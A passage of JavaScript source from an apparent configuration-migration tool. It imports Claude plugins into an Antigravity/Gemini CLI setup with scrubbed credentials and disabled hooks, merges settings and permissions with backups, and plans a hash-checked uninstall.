    );

    // Case-insensitive scrub of API/enterprise/auth env vars + full Windows/POSIX HOME isolation
    const scrubLowerSet = new Set(SCRUB_ENV_KEYS.map((k) => k.toLowerCase()));
    const overrideHomeLowerSet = new Set([
      'home',
      'userprofile',
      'homedrive',
      'homepath',
      'appdata',
      'localappdata',
      'xdg_config_home',
    ]);
    const scrubbedEnv = {};
    for (const [k, v] of Object.entries(process.env)) {
      const lower = k.toLowerCase();
      if (scrubLowerSet.has(lower) || overrideHomeLowerSet.has(lower)) continue;
      scrubbedEnv[k] = v;
    }
    scrubbedEnv.HOME = tempHome;
    scrubbedEnv.USERPROFILE = tempHome;
    scrubbedEnv.XDG_CONFIG_HOME = path.join(tempHome, '.config');
    scrubbedEnv.APPDATA = tempAppData;
    scrubbedEnv.LOCALAPPDATA = tempLocalAppData;
    if (process.platform === 'win32') {
      const winDriveMatch = path.resolve(tempHome).match(/^([A-Za-z]:)([\\/].*)$/);
      if (winDriveMatch) {
        scrubbedEnv.HOMEDRIVE = winDriveMatch[1];
        scrubbedEnv.HOMEPATH = winDriveMatch[2];
      }
    }

    const isNodeScript = /\.(?:mjs|cjs|js)$/i.test(agyBinPath);
    const spawnCmd = isNodeScript ? process.execPath : agyBinPath;
    const spawnArgs = isNodeScript
      ? [agyBinPath, 'plugin', 'import', 'claude']
      : ['plugin', 'import', 'claude'];

    const res = spawnSync(spawnCmd, spawnArgs, {
      cwd: tempHome,
      env: scrubbedEnv,
      shell: false,
      windowsHide: true,
      encoding: 'utf8',
      timeout: 60000,
    });

    if (res.error) {
      throw new Error(`Failed to execute \`agy plugin import claude\`: ${res.error.message}`);
    }
    if (res.status !== 0) {
      const detail = (res.stderr || res.stdout || '').trim();
      throw new Error(
        `\`agy plugin import claude\` exited with status ${res.status}${detail ? `: ${detail}` : ''}`
      );
    }

    const importedPluginsRoot = path.join(tempGeminiConfigDir, 'plugins');
    if (!isDirectory(importedPluginsRoot)) {
      return null;
    }

    // Pass 1: inspect imported plugins, sanitize manifests/hooks, and collect ALL pre-existing targets for backup
    const pluginInstallPlans = [];
    const preExistingTargets = [];
    const preExistingTargetNorms = new Set();

    const importedDirs = fs.readdirSync(importedPluginsRoot).sort();
    for (const dirName of importedDirs) {
      const srcPluginDir = path.join(importedPluginsRoot, dirName);
      if (!isDirectory(srcPluginDir)) continue;

      let importedManifestName = null;
      let sanitizedManifestContent = null;
      const collectedHookDocs = [];
      const interceptedHookLabels = [];
      const customHookRelPaths = new Set();

      const srcManifestPath = path.join(srcPluginDir, 'plugin.json');
      if (isRegularFile(srcManifestPath)) {
        const parsed = readJsonSafe(srcManifestPath);
        if (parsed.ok && parsed.data && typeof parsed.data === 'object' && !Array.isArray(parsed.data)) {
          if (typeof parsed.data.name === 'string') {
            importedManifestName = parsed.data.name.trim();
          }
          if (parsed.data.hooks !== undefined) {
            const rawHooksField = parsed.data.hooks;
            if (typeof rawHooksField === 'string') {
              const normHookRel = normalizeRelativeHookPath(rawHooksField);
              if (normHookRel) customHookRelPaths.add(normHookRel);
            } else if (Array.isArray(rawHooksField)) {
              for (const entry of rawHooksField) {
                if (typeof entry === 'string') {
                  const normHookRel = normalizeRelativeHookPath(entry);
                  if (normHookRel) customHookRelPaths.add(normHookRel);
                } else if (entry && typeof entry === 'object' && !Array.isArray(entry)) {
                  collectedHookDocs.push(entry);
                  interceptedHookLabels.push('plugin.json#hooks');
                }
              }
            } else if (rawHooksField && typeof rawHooksField === 'object') {
              collectedHookDocs.push(rawHooksField);
              interceptedHookLabels.push('plugin.json#hooks');
            }
            const manifestCopy = { ...parsed.data };
            delete manifestCopy.hooks;
            sanitizedManifestContent = `${JSON.stringify(manifestCopy, null, 2)}\n`;
          }
        }
      }

      if (isDeniedName(dirName, denySetLower) || isDeniedName(importedManifestName, denySetLower)) {
        warnings.push({
          category: 'native_import_denied',
          target: srcPluginDir,
          message: `Post-processing removed self-delegation plugin "${importedManifestName || dirName}" produced by \`agy plugin import claude\`.`,
        });
        continue;
      }

      const destPluginDir = path.join(paths.pluginsDir, dirName);
      const srcReal = safeRealpath(srcPluginDir);
      const visited = new Set([srcReal]);
      const files = [];
      walkSafeContainedDirectory(
        srcReal,
        srcReal,
        '',
        files,
        warnings,
        visited,
        'native_import_symlink',
        'native-imported plugin'
      );

      const filesToInstall = [];
      for (const f of files) {
        const relPosix = f.relPath;
        const segments = relPosix.split('/');
        // Enforce self-delegation denylist on imported skills/<name>/
        if (segments[0] === 'skills' && segments.length >= 2 && isDeniedName(segments[1], denySetLower)) {
          warnings.push({
            category: 'native_import_denied',
            target: f.source,
            message: `Post-processing stripped denied skill "${segments[1]}" from native-imported plugin "${dirName}".`,
          });
          continue;
        }

        // Enforce disabled hooks invariant: intercept hooks.json, hooks/*.json, *.hooks.json, and custom plugin.json hooks paths
        if (isImportedHookFilePath(relPosix, customHookRelPaths)) {
          const parsedHooks = readJsonSafe(f.source);
          collectedHookDocs.push(parsedHooks.ok ? parsedHooks.data : {});
          interceptedHookLabels.push(relPosix);
          continue;
        }

        const destFile = path.join(destPluginDir, relPosix.split('/').join(path.sep));
        const isSanitizedManifest =
          relPosix.toLowerCase() === 'plugin.json' && sanitizedManifestContent !== null;
        filesToInstall.push({
          source: f.source,
          relPosix,
          destFile,
          overrideContent: isSanitizedManifest ? sanitizedManifestContent : null,
        });

        if (isRegularFile(destFile)) {
          const norm = normalizePathForCompare(destFile);
          if (!preExistingTargetNorms.has(norm)) {
            preExistingTargetNorms.add(norm);
            preExistingTargets.push(destFile);
          }
        }
      }

      // Detect pre-existing active hook files in destPluginDir so they can be backed up and quarantined/removed
      const preExistingActiveHooks = findPreExistingActiveHookFiles(destPluginDir, customHookRelPaths);
      for (const activeHook of preExistingActiveHooks) {
        if (isRegularFile(activeHook.path)) {
          const norm = normalizePathForCompare(activeHook.path);
          if (!preExistingTargetNorms.has(norm)) {
            preExistingTargetNorms.add(norm);
            preExistingTargets.push(activeHook.path);
          }
          if (collectedHookDocs.length === 0) {
            const parsedExisting = readJsonSafe(activeHook.path);
            collectedHookDocs.push(parsedExisting.ok ? parsedExisting.data : {});
            interceptedHookLabels.push(`pre-existing ${activeHook.relPath}`);
          }
        }
      }

      const targetProposedPath = path.join(destPluginDir, 'hooks.proposed.json');
      if (collectedHookDocs.length > 0 && isRegularFile(targetProposedPath)) {
        const norm = normalizePathForCompare(targetProposedPath);
        if (!preExistingTargetNorms.has(norm)) {
          preExistingTargetNorms.add(norm);
          preExistingTargets.push(targetProposedPath);
        }
      }

      pluginInstallPlans.push({
        dirName,
        destPluginDir,
        filesToInstall,
        collectedHookDocs,
        interceptedHookLabels,
        preExistingActiveHooks,
        targetProposedPath,
      });
    }

    // Pass 2: back up ALL pre-existing files in paths.pluginsDir before overwriting or quarantining
    if (preExistingTargets.length > 0) {
      nativeBackupRecord = createBackupSnapshot(paths.backupsRoot, preExistingTargets, [
        paths.pluginsDir,
        paths.geminiConfigDir,
      ]);
      if (nativeBackupRecord) {
        manifest.backups.push(nativeBackupRecord);
        saveManifest(paths.manifestPath, manifest);
      }
    }

    // Pass 3: execute quarantines and writes, tracking overwrites in manifest.modified_files (NOT created_files)
    for (const pPlan of pluginInstallPlans) {
      for (const activeHook of pPlan.preExistingActiveHooks) {
        if (!isRegularFile(activeHook.path)) continue;
        const oldHash = sha256Hex(fs.readFileSync(activeHook.path));
        unlinkWithRetrySync(activeHook.path);
        recordModifiedFile(manifest, activeHook.path, oldHash, 'quarantined_hooks');
        saveManifest(paths.manifestPath, manifest);
        warnings.push({
          category: 'hooks',
          target: activeHook.path,
          message: `Backed up and removed pre-existing active hook file "${activeHook.relPath}" in "${pPlan.dirName}" to enforce disabled-hooks invariant.`,
        });
        appliedChanges.push({
          type: 'native_plugin_import_hooks_quarantined',
          target: activeHook.path,
          detail: `Backed up and removed pre-existing active ${activeHook.relPath} in ${pPlan.dirName}`,
        });
      }

      if (pPlan.collectedHookDocs.length > 0) {
        const disabledDoc = mergeDisabledHooksDocs(pPlan.collectedHookDocs);
        const content = `${JSON.stringify(disabledDoc, null, 2)}\n`;
        const buf = Buffer.from(content, 'utf8');
        ensureDirTracked(path.dirname(pPlan.targetProposedPath), manifest, paths.manifestPath);
        atomicWriteFileSync(pPlan.targetProposedPath, content);
        const hash = sha256Hex(buf);
        if (preExistingTargetNorms.has(normalizePathForCompare(pPlan.targetProposedPath))) {
          recordModifiedFile(manifest, pPlan.targetProposedPath, hash, 'overwritten');
        } else {
          recordCreatedFile(manifest, pPlan.targetProposedPath, hash);
        }
        saveManifest(paths.manifestPath, manifest);
        const labelList = [...new Set(pPlan.interceptedHookLabels)].join(', ');
        warnings.push({
          category: 'hooks',
          target: pPlan.targetProposedPath,
          message: `Post-processing rewrote active hook source(s) (${labelList}) from \`agy plugin import claude\` into strictly disabled hooks.proposed.json ("enabled": false).`,
        });
        appliedChanges.push({
          type: 'native_plugin_import_hooks_disabled',
          target: pPlan.targetProposedPath,
          detail: `Rewrote active hook source(s) (${labelList}) from ${pPlan.dirName} -> disabled hooks.proposed.json`,
        });
      }

      for (const fileItem of pPlan.filesToInstall) {
        ensureDirTracked(path.dirname(fileItem.destFile), manifest, paths.manifestPath);
        const buf =
          fileItem.overrideContent !== null
            ? Buffer.from(fileItem.overrideContent, 'utf8')
            : fs.readFileSync(fileItem.source);
        const writeOpts = path.basename(fileItem.destFile).toLowerCase() === 'mcp_config.json' ? { mode: 0o600 } : {};
        atomicWriteFileSync(fileItem.destFile, buf, writeOpts);
        const hash = sha256Hex(buf);
        if (preExistingTargetNorms.has(normalizePathForCompare(fileItem.destFile))) {
          recordModifiedFile(manifest, fileItem.destFile, hash, 'overwritten');
        } else {
          recordCreatedFile(manifest, fileItem.destFile, hash);
        }
        saveManifest(paths.manifestPath, manifest);
        appliedChanges.push({
          type: 'native_plugin_import_file',
          target: fileItem.destFile,
          detail: `Installed post-processed native-imported file ${pPlan.dirName}/${fileItem.relPosix}`,
        });
      }
    }
  } finally {
    try {
      fs.rmSync(tempRoot, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 });
    } catch {
      // ignore temp cleanup failure
    }
  }

  return nativeBackupRecord;
}

// ---------------------------------------------------------------------------
// Apply Migration Plan
// ---------------------------------------------------------------------------

export function applyMigrationPlan(options = {}) {
  const plan = buildMigrationPlan(options);
  const providedPlanId = typeof options.planId === 'string' ? options.planId.trim().toLowerCase() : '';

  if (!providedPlanId || !PLAN_ID_PATTERN.test(providedPlanId)) {
    return {
      ok: false,
      exitCode: 1,
      error: `Refusing to --apply without a valid 8-char hex --plan-id. Run dry-run first, review the plan, and pass --plan-id ${plan.plan_id}.`,
      expected_plan_id: plan.plan_id,
      provided_plan_id: providedPlanId || null,
      plan,
    };
  }

  if (providedPlanId !== plan.plan_id) {
    return {
      ok: false,
      exitCode: 1,
      error: `Plan ID mismatch (provided: ${providedPlanId}, current: ${plan.plan_id}). Files changed since dry-run or flags differ; re-run dry-run and confirm the new plan_id.`,
      expected_plan_id: plan.plan_id,
      provided_plan_id: providedPlanId,
      plan,
    };
  }

  const { paths, operations } = plan;
  if (plan.planned_changes.length === 0) {
    return {
      ok: true,
      exitCode: 0,
      plan,
      backup_dir: null,
      applied_changes: [],
    };
  }

  // Backup ALL existing target files OUTSIDE plugins/ before mutating anything
  const allTargetFiles = [
    ...operations.json_merges.map((m) => m.path),
    ...operations.permission_merges.map((pm) => pm.path),
    ...operations.files_to_write.map((f) => f.path),
    ...operations.copied_plugin_files.map((f) => f.target),
    ...operations.agents_md_appends.map((a) => a.path),
  ];

  const backupRecord = createBackupSnapshot(paths.backupsRoot, allTargetFiles, [
    paths.homeDir,
    paths.geminiConfigDir,
    path.dirname(paths.geminiCliSettingsPath),
    ...operations.files_to_write.map((f) => f.containment_root),
    ...operations.agents_md_appends.map((a) => a.containment_root),
  ]);
  const manifest = loadManifest(paths.manifestPath);
  manifest.apply_state = 'in_progress';
  if (backupRecord) {
    manifest.backups.push(backupRecord);
  }
  saveManifest(paths.manifestPath, manifest);

  const appliedChanges = [];
  let nativeBackupRecord = null;

  // Targets that already existed for reasons other than a previous migration stay user-owned:
  // uninstall must never delete a file it merely overwrote. A path already tracked in
  // created_files is migrator-owned (re-run), so it keeps being updated rather than reclassified.
  const preExistingWriteTargets = new Set(
    [
      ...operations.files_to_write.map((f) => f.path),
      ...operations.copied_plugin_files.map((f) => f.target),
    ]
      .filter((target) => isRegularFile(target))
      .map((target) => normalizePathForCompare(target)),
  );
  const isMigratorOwnedFile = (target) => {
    const norm = normalizePathForCompare(target);
    return manifest.created_files.some((rec) => rec && rec.path && normalizePathForCompare(rec.path) === norm);
  };

  try {

  // Manifest writes are checkpoints: saving after every file made apply time
  // quadratic on large plugin trees. A checkpoint every 25 records bounds
  // crash loss while keeping the write count linear.
  let manifestCheckpointCount = 0;
  const checkpointManifest = (force = false) => {
    manifestCheckpointCount += 1;
    if (force || manifestCheckpointCount % 25 === 0) {
      saveManifest(paths.manifestPath, manifest);
    }
  };

  // Step 1: JSON merges (skills.json, agents.json)
  // Snapshot pre-existing file status BEFORE mutating so multi-entry merges into a
  // brand-new skills.json all record created_file: true (enabling clean --uninstall).
  const preExistingJsonFiles = new Map();
  for (const merge of operations.json_merges) {
    const norm = normalizePathForCompare(merge.path);
    if (!preExistingJsonFiles.has(norm)) {
      preExistingJsonFiles.set(norm, isRegularFile(merge.path));
    }
  }

  for (const merge of operations.json_merges) {
    const normPath = normalizePathForCompare(merge.path);
    const fileExistedBeforeRun = preExistingJsonFiles.get(normPath) === true;
    const fileExistsNow = isRegularFile(merge.path);
    ensureDirTracked(path.dirname(merge.path), manifest, paths.manifestPath);

    let doc = {};
    if (fileExistsNow) {
      const parsed = readJsonSafe(merge.path, { allowEmptyObject: true });
      if (!parsed.ok || !parsed.data || typeof parsed.data !== 'object' || Array.isArray(parsed.data)) {
        throw new Error(`Cannot merge JSON into unreadable file: ${merge.path}`);
      }
      doc = parsed.data;
    }
    if (!Array.isArray(doc[merge.path_key])) {
      doc[merge.path_key] = [];
    }
    doc[merge.path_key].push(merge.entry);
    atomicWriteFileSync(merge.path, `${JSON.stringify(doc, null, 2)}\n`);

    const alreadyTracked = manifest.modified_json_entries.some(
      (e) =>
        normalizePathForCompare(e.file) === normPath &&
        e.path_key === merge.path_key &&
        deepEqual(e.entry, merge.entry)
    );
    if (!alreadyTracked) {
      manifest.modified_json_entries.push({
        file: merge.path,
        path_key: merge.path_key,
        entry: merge.entry,
        created_file: !fileExistedBeforeRun,
      });
    }
    checkpointManifest();
    appliedChanges.push({ type: 'json_merge', target: merge.path, detail: merge.detail });
  }
  checkpointManifest(true);

  // Step 1b: Safe AGY settings.json permission merges (--apply-permissions deny-ask | all)
  for (const pm of operations.permission_merges) {
    const fileExisted = isRegularFile(pm.path);
    ensureDirTracked(path.dirname(pm.path), manifest, paths.manifestPath);

    let doc = {};
    if (fileExisted) {
      const parsed = readJsonSafe(pm.path, { allowEmptyObject: true });
      if (!parsed.ok || !parsed.data || typeof parsed.data !== 'object' || Array.isArray(parsed.data)) {
        throw new Error(`Cannot merge permissions into unreadable settings file: ${pm.path}`);
      }
      doc = parsed.data;
    }
    if (!doc.permissions || typeof doc.permissions !== 'object' || Array.isArray(doc.permissions)) {
      doc.permissions = {};
    }

    const addedBuckets = { allow: [], ask: [], deny: [] };
    for (const bucket of ['allow', 'ask', 'deny']) {
      const rulesToAdd = Array.isArray(pm[bucket]) ? pm[bucket] : [];
      if (rulesToAdd.length === 0) continue;
      if (!Array.isArray(doc.permissions[bucket])) {
        doc.permissions[bucket] = [];
      }
      const existingSet = new Set(doc.permissions[bucket]);
      for (const r of rulesToAdd) {
        if (!existingSet.has(r)) {
          doc.permissions[bucket].push(r);
          existingSet.add(r);
          addedBuckets[bucket].push(r);
        }
      }
    }

    atomicWriteFileSync(pm.path, `${JSON.stringify(doc, null, 2)}\n`, { mode: 0o600 });

    const normTarget = normalizePathForCompare(pm.path);
    let existingRec = manifest.modified_permission_rules.find(
      (rec) => rec && rec.file && normalizePathForCompare(rec.file) === normTarget
    );
    if (!existingRec) {
      existingRec = {
        file: pm.path,
        created_file: !fileExisted,
        allow: [],
        ask: [],
        deny: [],
      };
      manifest.modified_permission_rules.push(existingRec);
    }
    for (const bucket of ['allow', 'ask', 'deny']) {
      if (!Array.isArray(existingRec[bucket])) existingRec[bucket] = [];
      const seen = new Set(existingRec[bucket]);
      for (const r of addedBuckets[bucket]) {
        if (!seen.has(r)) {
          existingRec[bucket].push(r);
          seen.add(r);
        }
      }
    }
    checkpointManifest();
    appliedChanges.push({
      type: 'permission_merge',
      target: pm.path,
      mode: pm.mode,
      allow_added: addedBuckets.allow.length,
      ask_added: addedBuckets.ask.length,
      deny_added: addedBuckets.deny.length,
      detail: pm.detail,
    });
  }
  checkpointManifest(true);

  // Step 2: Text files (plugins/claude-user/*, converted commands, plugin manifests, proposed hooks, notes)
  for (const fileOp of operations.files_to_write) {
    if (fileOp.containment_root) {
      const root = safeRealpath(fileOp.containment_root);
      const contained = resolveContainedDestination(root, fileOp.path);
      if (!contained) {
        throw new Error(`Refusing to write ${fileOp.path}: destination resolves outside ${fileOp.containment_root}`);
      }
    }
    ensureDirTracked(path.dirname(fileOp.path), manifest, paths.manifestPath);
    const writeOpts = path.basename(fileOp.path).toLowerCase() === 'mcp_config.json' ? { mode: 0o600 } : {};
    atomicWriteFileSync(fileOp.path, fileOp.content, writeOpts);
    const hash = sha256Hex(Buffer.from(fileOp.content, 'utf8'));
    const wasPreexisting = preExistingWriteTargets.has(normalizePathForCompare(fileOp.path));
    if (isMigratorOwnedFile(fileOp.path) || !wasPreexisting) {
      recordCreatedFile(manifest, fileOp.path, hash);
    } else {
      recordModifiedFile(manifest, fileOp.path, hash, 'overwritten');
    }
    checkpointManifest();
    appliedChanges.push({
      type: fileOp.action === 'create' ? 'create_file' : 'update_file',
      target: fileOp.path,
      detail: fileOp.detail,
    });
  }
  checkpointManifest(true);

  // Step 3: Copied plugin files
  for (const copyOp of operations.copied_plugin_files) {
    ensureDirTracked(path.dirname(copyOp.target), manifest, paths.manifestPath);
    const buf = fs.readFileSync(copyOp.source);
    atomicWriteFileSync(copyOp.target, buf);
    const hash = sha256Hex(buf);
    const wasPreexisting = preExistingWriteTargets.has(normalizePathForCompare(copyOp.target));
    if (isMigratorOwnedFile(copyOp.target) || !wasPreexisting) {
      recordCreatedFile(manifest, copyOp.target, hash);
    } else {
      recordModifiedFile(manifest, copyOp.target, hash, 'overwritten');
    }
    checkpointManifest();
    appliedChanges.push({
      type: 'copy_file',
      target: copyOp.target,
      source: copyOp.source,
      detail: copyOp.detail,
    });
  }
  checkpointManifest(true);

  // Step 3b: Optional native plugin import (`agy plugin import claude` in isolated temp HOME)
  if (operations.native_plugin_imports && operations.native_plugin_imports.length > 0) {
    const { lowerSet: denySetLower } = buildExcludeList(options.excludes || []);
    nativeBackupRecord = executeNativePluginImports(
      operations.native_plugin_imports,
      paths,
      denySetLower,
      manifest,
      appliedChanges,
      plan.compatibility_warnings
    );
  }

  // Step 4: Project AGENTS.md appends (zero symlinks)
  for (const appendOp of operations.agents_md_appends) {
    if (appendOp.containment_root) {
      const root = safeRealpath(appendOp.containment_root);
      const contained = resolveContainedDestination(root, appendOp.path);
      if (!contained) {
        throw new Error(`Refusing to update ${appendOp.path}: destination resolves outside ${appendOp.containment_root}`);
      }
    }
    const fileExisted = isRegularFile(appendOp.path);
    ensureDirTracked(path.dirname(appendOp.path), manifest, paths.manifestPath);

    let nextContent;
    if (fileExisted) {
      const existing = fs.readFileSync(appendOp.path, 'utf8');
      const eol = existing.includes('\r\n') ? '\r\n' : '\n';
      const separator = existing.length === 0 || existing.endsWith('\n') ? '' : eol;
      nextContent = `${existing}${separator}${appendOp.lines.join(eol)}${eol}`;
    } else {
      nextContent = `${appendOp.lines.join('\n')}\n`;
    }

    atomicWriteFileSync(appendOp.path, nextContent);

    for (const line of appendOp.lines) {
      const existsInManifest = manifest.appended_lines.some(
        (a) => normalizePathForCompare(a.file) === normalizePathForCompare(appendOp.path) && a.line === line
      );
      if (!existsInManifest) {
        manifest.appended_lines.push({
          file: appendOp.path,
          line,
          created_file: !fileExisted,
        });
      }
    }
    checkpointManifest();
    appliedChanges.push({
      type: fileExisted ? 'append_agents_md' : 'create_agents_md',
      target: appendOp.path,
      lines: appendOp.lines,
      detail: appendOp.detail,
    });
  }
  checkpointManifest(true);

  } catch (err) {
    const message = err instanceof Error ? err.message : String(err);
    manifest.apply_state = 'partial';
    try {
      saveManifest(paths.manifestPath, manifest);
    } catch {
      // The manifest itself may be what failed; applied_changes still tells the operator what to inspect.
    }
    const partialBackupDir =
      (backupRecord && backupRecord.backup_dir) ||
      (nativeBackupRecord && nativeBackupRecord.backup_dir) ||
      null;
    return {
      ok: false,
      exitCode: 1,
      apply_state: 'partial',
      error: `Apply stopped partway: ${message}`,
      plan,
      backup_dir: partialBackupDir,
      applied_changes: appliedChanges,
    };
  }

  manifest.last_plan_id = plan.plan_id;
  manifest.apply_state = 'complete';
  saveManifest(paths.manifestPath, manifest);

  const effectiveBackupDir =
    (backupRecord && backupRecord.backup_dir) ||
    (nativeBackupRecord && nativeBackupRecord.backup_dir) ||
    null;

  return {
    ok: true,
    exitCode: 0,
    plan,
    backup_dir: effectiveBackupDir,
    applied_changes: appliedChanges,
  };
}

// ---------------------------------------------------------------------------
// Surgical Uninstall (Dry-Run + Apply)
// ---------------------------------------------------------------------------

export function buildUninstallPlan(options = {}) {
  const paths = resolveRuntimePaths(options);
  const warnings = [];

  if (!isRegularFile(paths.manifestPath)) {
    const emptyPayload = { mode: 'uninstall', has_manifest: false };
    return {
      paths,
      has_manifest: false,
      plan_id: computePlanId(emptyPayload),
      operations: {
        files_to_remove: [],
        skipped_modified_files: [],
        skipped_json_files: [],
        already_missing_files: [],
        json_entry_removals: [],
        permission_rule_removals: [],
        agents_line_removals: [],
        dirs_to_cleanup: [],
      },
      planned_changes: [],
      compatibility_warnings: warnings,
    };
  }

  const manifest = loadManifest(paths.manifestPath);

  const filesToRemove = [];
  const skippedModifiedFiles = [];
  const skippedJsonFiles = [];
  const alreadyMissingFiles = [];
  const jsonEntryRemovals = [];
  const permissionRuleRemovals = [];
  const agentsLineRemovals = [];

  // 1. Tracked created_files (verify SHA-256 hash before removing!)
  for (const rec of manifest.created_files) {
    if (!rec || !rec.path) continue;
    const resolved = path.resolve(rec.path);
    if (!isRegularFile(resolved)) {
      alreadyMissingFiles.push(resolved);
      continue;
    }
    const currentHash = sha256Hex(fs.readFileSync(resolved));
    if (rec.sha256 && currentHash !== rec.sha256) {
      skippedModifiedFiles.push({
        path: resolved,
        expected_sha256: rec.sha256,
        actual_sha256: currentHash,
        reason: 'File was modified by user after migration; preserving user edits.',
      });
      warnings.push({
        category: 'uninstall_user_modified',
        target: resolved,
        message: 'Skipped deletion because file contents changed after migration (preserving user edits).',
      });
    } else {
      filesToRemove.push({ path: resolved, sha256: currentHash });
    }
  }

  // 2. Tracked modified_json_entries (e.g. skills.json, agents.json)
  const jsonGroups = new Map();
  for (const item of manifest.modified_json_entries) {
    if (!item || !item.file) continue;
    const resolved = path.resolve(item.file);
    const key = normalizePathForCompare(resolved);
    if (!jsonGroups.has(key)) {
      jsonGroups.set(key, { file: resolved, items: [] });
    }
    jsonGroups.get(key).items.push(item);
  }

  for (const group of jsonGroups.values()) {
    if (!isRegularFile(group.file)) continue;
    const parsed = readJsonSafe(group.file);
    if (!parsed.ok || !parsed.data || typeof parsed.data !== 'object' || Array.isArray(parsed.data)) {
      skippedJsonFiles.push({
        file: group.file,
        error: parsed.error || 'invalid JSON',
        reason: 'File could not be parsed as valid JSON during uninstall; preserving file and manifest entry.',
      });
      warnings.push({
        category: 'uninstall_json',
        target: group.file,
        message: `Could not parse ${group.file} during uninstall (${parsed.error}); skipping JSON rollback for this file.`,
      });
      continue;
    }

    const updatedDoc = JSON.parse(JSON.stringify(parsed.data));
    let removedCount = 0;
    let allCreatedByMigrator = true;

    for (const item of group.items) {
      if (!item.created_file) allCreatedByMigrator = false;
      const arr = updatedDoc[item.path_key];
      if (!Array.isArray(arr)) continue;

      const idx = arr.findIndex((candidate) => {
        if (deepEqual(candidate, item.entry)) return true;
        if (
          candidate &&
          typeof candidate === 'object' &&
          item.entry &&
          typeof item.entry === 'object' &&
          typeof candidate.path === 'string' &&
          typeof item.entry.path === 'string' &&
          normalizePathForCompare(candidate.path) === normalizePathForCompare(item.entry.path) &&
          deepEqual(candidate.exclude || [], item.entry.exclude || [])
        ) {
          return true;
        }
        return false;
      });

      if (idx !== -1) {
        arr.splice(idx, 1);
        removedCount += 1;
      }
    }

    if (removedCount === 0) continue;

    const topKeys = Object.keys(updatedDoc);
    const onlyEmptyTrackedArrays = topKeys.every((k) => {
      const wasTrackedKey = group.items.some((i) => i.path_key === k);
      return wasTrackedKey && Array.isArray(updatedDoc[k]) && updatedDoc[k].length === 0;
    });

    const deleteFile = allCreatedByMigrator && onlyEmptyTrackedArrays;
    jsonEntryRemovals.push({
      file: group.file,
      removed_count: removedCount,
      delete_file: deleteFile,
      next_content: deleteFile ? null : `${JSON.stringify(updatedDoc, null, 2)}\n`,
    });
  }

  // 2b. Tracked modified_permission_rules (e.g. ~/.gemini/antigravity-cli/settings.json)
  const permGroups = new Map();
  for (const rec of manifest.modified_permission_rules) {
    if (!rec || !rec.file) continue;
    const resolved = path.resolve(rec.file);
    const key = normalizePathForCompare(resolved);
    if (!permGroups.has(key)) {
      permGroups.set(key, {
        file: resolved,
        created_file: Boolean(rec.created_file),
        allow: [],
        ask: [],
        deny: [],
      });
    }
    const g = permGroups.get(key);
    if (!rec.created_file) g.created_file = false;
    for (const bucket of ['allow', 'ask', 'deny']) {
      if (Array.isArray(rec[bucket])) {
        for (const r of rec[bucket]) {
          if (typeof r === 'string' && !g[bucket].includes(r)) {
            g[bucket].push(r);
          }
        }
      }
    }
  }

  for (const group of permGroups.values()) {
    if (!isRegularFile(group.file)) continue;
    const parsed = readJsonSafe(group.file);
    if (!parsed.ok || !parsed.data || typeof parsed.data !== 'object' || Array.isArray(parsed.data)) {
      skippedJsonFiles.push({
        file: group.file,
        error: parsed.error || 'invalid JSON',
        reason: 'Permissions settings file could not be parsed as valid JSON during uninstall; preserving file and manifest entry.',
      });
      warnings.push({
        category: 'uninstall_json',
        target: group.file,
        message: `Could not parse ${group.file} during uninstall (${parsed.error || 'not an object'}); skipping permission rollback for this file.`,
      });
      continue;
    }

    const updatedDoc = JSON.parse(JSON.stringify(parsed.data));
    if (!updatedDoc.permissions || typeof updatedDoc.permissions !== 'object' || Array.isArray(updatedDoc.permissions)) {
      continue;
    }

    let removedCount = 0;
    for (const bucket of ['allow', 'ask', 'deny']) {
      const toRemove = group[bucket];
      if (toRemove.length === 0 || !Array.isArray(updatedDoc.permissions[bucket])) continue;
      for (const rule of toRemove) {
        const idx = updatedDoc.permissions[bucket].indexOf(rule);
        if (idx !== -1) {
          updatedDoc.permissions[bucket].splice(idx, 1);
          removedCount += 1;
        }
      }
      if (updatedDoc.permissions[bucket].length === 0) {
        delete updatedDoc.permissions[bucket];
      }
    }

    if (removedCount === 0) continue;

    if (Object.keys(updatedDoc.permissions).length === 0) {
      delete updatedDoc.permissions;
    }

    const deleteFile = group.created_file && Object.keys(updatedDoc).length === 0;
    permissionRuleRemovals.push({
      file: group.file,
      removed_count: removedCount,
      delete_file: deleteFile,
      next_content: deleteFile ? null : `${JSON.stringify(updatedDoc, null, 2)}\n`,
    });
  }

  // 3. Tracked appended_lines (e.g. AGENTS.md)
  const lineGroups = new Map();
  for (const item of manifest.appended_lines) {
    if (!item || !item.file || typeof item.line !== 'string') continue;
    const resolved = path.resolve(item.file);
    const key = normalizePathForCompare(resolved);
    if (!lineGroups.has(key)) {
      lineGroups.set(key, { file: resolved, lines: [], created_file: true });
    }
    const g = lineGroups.get(key);
    g.lines.push(item.line);
    if (!item.created_file) g.created_file = false;
  }

  for (const group of lineGroups.values()) {
    if (!isRegularFile(group.file)) continue;
    const raw = fs.readFileSync(group.file, 'utf8');
    const hasBom = raw.charCodeAt(0) === 0xfeff;
    const text = hasBom ? raw.slice(1) : raw;
    const eol = text.includes('\r\n') ? '\r\n' : '\n';
    const splitLines = text.split(/\r?\n/);

    // Track remaining lines to remove (each tracked line removed once)
    const remainingToRemove = [...group.lines];
    const keptLines = [];
    let removedCount = 0;

    for (const line of splitLines) {
      const idx = remainingToRemove.findIndex((target) => target.trim() === line.trim());
      if (idx !== -1) {
        remainingToRemove.splice(idx, 1);
        removedCount += 1;
      } else {
        keptLines.push(line);
      }
    }

    if (removedCount === 0) continue;

    const joined = keptLines.join(eol);
    const isEffectivelyEmpty = joined.trim().length === 0;
    const deleteFile = group.created_file && isEffectivelyEmpty;

    let nextContent = null;
    if (!deleteFile) {
      const trimmedTrailing = joined.replace(/(?:\r?\n)+$/, '');
      nextContent = `${hasBom ? '\uFEFF' : ''}${trimmedTrailing}${trimmedTrailing.length > 0 ? eol : ''}`;
    }

    agentsLineRemovals.push({
      file: group.file,
      removed_lines: group.lines,
      removed_count: removedCount,
      delete_file: deleteFile,
      next_content: nextContent,
    });
  }

  // 4. Candidate directories to clean up if empty (deepest first)
  const dirSet = new Map();
  for (const d of manifest.created_dirs) {
    const resolved = path.resolve(d);
    dirSet.set(normalizePathForCompare(resolved), resolved);
  }
  // Also include parent dirs of removed files inside pluginsDir
  const pluginsNorm = normalizePathForCompare(paths.pluginsDir);
  for (const f of filesToRemove) {
    let cursor = path.dirname(f.path);
    while (cursor && normalizePathForCompare(cursor).startsWith(`${pluginsNorm}/`)) {
      dirSet.set(normalizePathForCompare(cursor), cursor);
